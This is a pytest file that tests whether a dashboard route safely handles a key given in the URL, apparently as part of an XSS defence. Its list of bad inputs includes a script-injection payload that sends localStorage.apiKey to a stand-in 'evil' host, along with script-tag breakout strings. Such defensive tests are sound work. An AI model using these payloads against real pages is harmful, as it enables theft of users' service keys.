"""
/dashboard?key= is written into the page's HTML and script. A crafted link must not be able to run script there: the page keeps
the customer's service key in the browser (owner 2026-12-23).

The real route body is taken from main.py and run on its own, with main.py's own top-level imports, so a name the route needs but
main.py does not import fails here too.
"""
import ast
import asyncio
import os
import types

import pytest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PLAIN_IMPORTS = {'re', 'html', 'os', 'json', 'hmac', 'typing'}


@pytest.fixture(scope='module')
def render():
    with open(os.path.join(ROOT, 'main.py'), encoding='utf-8') as f:
        tree = ast.parse(f.read())
    keep = [n for n in tree.body
            if (isinstance(n, ast.Import) and {a.name for a in n.names} <= PLAIN_IMPORTS)
            or (isinstance(n, ast.ImportFrom) and n.module in PLAIN_IMPORTS)]
    route = next(n for n in tree.body if isinstance(n, ast.AsyncFunctionDef) and n.name == 'portfolio_dashboard')
    route.decorator_list = []
    ns = {'Request': object, 'HTMLResponse': lambda content=None, **kw: content}
    exec(compile(ast.Module(body=keep + [route], type_ignores=[]), 'main.py', 'exec'), ns)

    def go(**params):
        out = asyncio.run(ns['portfolio_dashboard'](types.SimpleNamespace(query_params=params)))
        return out if isinstance(out, str) else out.body.decode('utf-8')
    return go


GOOD = 'nk_' + 'aB3_-x' * 7 + 'Z'


def test_a_real_key_is_still_filled_in(render):
    page = render(key=GOOD)
    assert "let currentApiKey = '%s';" % GOOD in page
    assert 'value="%s"' % GOOD in page
    assert render(key=' %s\n' % GOOD) == page          # a copied link with a stray space keeps working


def test_no_key_shows_the_login_form(render):
    assert "let currentApiKey = '';" in render()


@pytest.mark.parametrize('bad', [
    "';fetch('//evil/?k='+localStorage.apiKey);//",
    '"><script>alert(1)</script>',
    '</script><script>alert(1)</script>',
    '\\', 'nk_abc\u2028x', "nk_abc'", 'nk_a b', 'x' * 201,
])
def test_a_crafted_key_never_reaches_the_page(render, bad):
    assert render(key=bad) == render()
